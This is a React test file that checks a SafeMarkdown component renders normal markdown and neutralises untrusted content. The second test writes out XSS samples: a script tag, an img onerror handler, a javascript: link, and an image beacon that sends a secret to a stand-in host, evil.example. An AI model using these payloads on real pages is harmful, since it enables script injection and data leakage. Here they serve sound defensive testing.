import { render, screen } from '@testing-library/react';
import { describe, expect, it } from 'vitest';
import { SafeMarkdown } from './SafeMarkdown';

describe('SafeMarkdown (D-13 untrusted-content safeguards)', () => {
  it('renders headings, lists, code blocks, blockquotes, and GFM tables cleanly', () => {
    const sample = `# Title

Paragraph with **bold**, *italic*, and \`inlineCode\`.

- Item A
- Item B

> Quoted note

| Col 1 | Col 2 |
| --- | --- |
| Val 1 | Val 2 |

\`\`\`ts
const x = 1;
\`\`\`
`;

    render(<SafeMarkdown content={sample} />);

    expect(screen.getByRole('heading', { name: 'Title', level: 1 })).toBeInTheDocument();
    expect(screen.getByText('bold')).toBeInTheDocument();
    expect(screen.getByText('inlineCode')).toBeInTheDocument();
    expect(screen.getByText('Item A')).toBeInTheDocument();
    expect(screen.getByText('Quoted note')).toBeInTheDocument();
    expect(screen.getByText('Val 2')).toBeInTheDocument();
    expect(screen.getByText('const x = 1;')).toBeInTheDocument();
  });

  it('neutralizes raw HTML/scripts, blocks external images, and blocks javascript: links', () => {
    const malicious = `
<script>window.__xss = true;</script>
<img src="https://evil.example/pixel.png" onerror="alert(1)" />

![Leak](https://evil.example/beacon?secret=123)
[Click me](javascript:alert(1))
[Safe Ref](docs/adr/0010.md)
`;

    const { container } = render(<SafeMarkdown content={malicious} />);

    // Zero <script>, <img>, or executable <a> elements created
    expect(container.querySelector('script')).toBeNull();
    expect(container.querySelector('img')).toBeNull();
    expect(container.querySelector('a')).toBeNull();

    // Untrusted tags appear strictly as inert text
    expect(screen.getByText(/<script>window\.__xss = true;<\/script>/)).toBeInTheDocument();

    // External image replaced with explicit local-first placeholder
    expect(
      screen.getByText(/\[image not loaded: Leak <https:\/\/evil\.example\/beacon\?secret=123>\]/),
    ).toBeInTheDocument();

    // Unsafe scheme blocked explicitly while safe relative link destination is transparent
    expect(screen.getByText('[blocked link: Click me]')).toBeInTheDocument();
    expect(screen.getByText('Safe Ref')).toBeInTheDocument();
    expect(screen.getByText('<docs/adr/0010.md>')).toBeInTheDocument();
  });
});
